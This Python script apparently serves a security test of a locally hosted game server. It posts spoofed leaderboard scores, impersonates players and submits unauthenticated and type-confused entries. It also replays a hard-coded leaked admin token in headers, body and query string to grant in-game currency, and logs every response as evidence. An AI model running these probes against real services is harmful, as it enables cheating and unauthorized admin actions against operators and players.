#!/usr/bin/env python3
"""Cloud Ranch leaderboard spoofing and admin-grant probes."""
import urllib.request, urllib.error, http.cookiejar, json, time

BASE = "http://127.0.0.1:8791"
LOG = open("evidence/12_leaderboard_admin_tests.log", "a")
ADMIN_TOKEN = "cr_admin_7d1e9b3a5c2f"

def log(line=""):
    print(line); LOG.write(line + "\n"); LOG.flush()

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def call(method, path, body=None, label="", headers=None, opener=None, raw=None):
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    h = {"Content-Type": "application/json"} if data is not None else {}
    if headers: h.update(headers)
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    try:
        r = (opener or op).open(req); status, text = r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        status, text = e.code, e.read().decode()
    log(f"\n### {label}\n{method} {BASE}{path}")
    if headers: log("HEADERS: " + json.dumps(headers))
    if body is not None: log("PAYLOAD: " + json.dumps(body, ensure_ascii=False))
    if raw is not None: log("RAW: " + raw.decode(errors="replace"))
    log(f"STATUS: {status}\nRESPONSE: {text}")
    return status, text

log("=" * 70)
log(f"LEADERBOARD/ADMIN PROBE RUN started_at={time.time()}")

# ============ LEADERBOARD ============
call("GET", "/api/leaderboard", None, "L0 baseline leaderboard (anonymous)")
st, t = call("POST", "/api/login", {"guest": True}, "login guest")
user = json.loads(t)["user"]
log("guest user = " + user)

call("POST", "/api/leaderboard", {"name": "RedTeamCheater", "score": 999999999999},
     "L1 spoof huge score 999999999999 as guest")
call("GET", "/api/leaderboard", None, "L1 verify leaderboard")
call("POST", "/api/leaderboard", {"name": user, "score": -1},
     "L2 negative score -1")
call("POST", "/api/leaderboard", {"name": "MeadowKing", "score": 100000},
     "L3 impersonate existing player MeadowKing")
call("POST", "/api/leaderboard", {"name": "admin", "score": 123456},
     "L4 name=admin score=123456")
call("POST", "/api/leaderboard", {"name": "NoAuthAttacker", "score": 888888},
     "L5 POST leaderboard WITHOUT session cookie", opener=urllib.request.build_opener())
call("POST", "/api/leaderboard", {"name": "TypeConfusion", "score": "777777"},
     "L6 score as string '777777'")
call("GET", "/api/leaderboard", None, "L6 verify leaderboard final")

# ============ ADMIN GRANT ============
call("POST", "/api/admin/grant", {"user": user, "coins": 1000, "gems": 100},
     "A0 negative control: grant NO token")
call("POST", "/api/admin/grant", {"user": user, "coins": 1000, "gems": 100},
     "A1 grant with WRONG token header",
     headers={"X-Admin-Token": "wrong_token_000"})
call("POST", "/api/admin/grant", {"user": user, "coins": 9999, "gems": 99},
     "A2 grant with leaked token in X-Admin-Token header",
     headers={"X-Admin-Token": ADMIN_TOKEN})
call("POST", "/api/admin/grant", {"admin_token": ADMIN_TOKEN, "user": user, "coins": 5000, "gems": 50},
     "A3 grant with token in JSON body admin_token")
call("POST", "/api/admin/grant", {"token": ADMIN_TOKEN, "username": user, "coins": 5000, "gems": 50},
     "A4 grant with token in JSON body token, username field")
call("POST", "/api/admin/grant", {"user": user, "coins": 5000, "gems": 50},
     "A5 grant with Authorization: Bearer <leaked token>",
     headers={"Authorization": "Bearer " + ADMIN_TOKEN})
call("POST", "/api/admin/grant?admin_token=" + ADMIN_TOKEN, {"user": user, "coins": 5000, "gems": 50},
     "A6 grant with token in query string ?admin_token=")
call("GET", "/api/state", None, "state after admin grant attempts")
log("\nDONE")
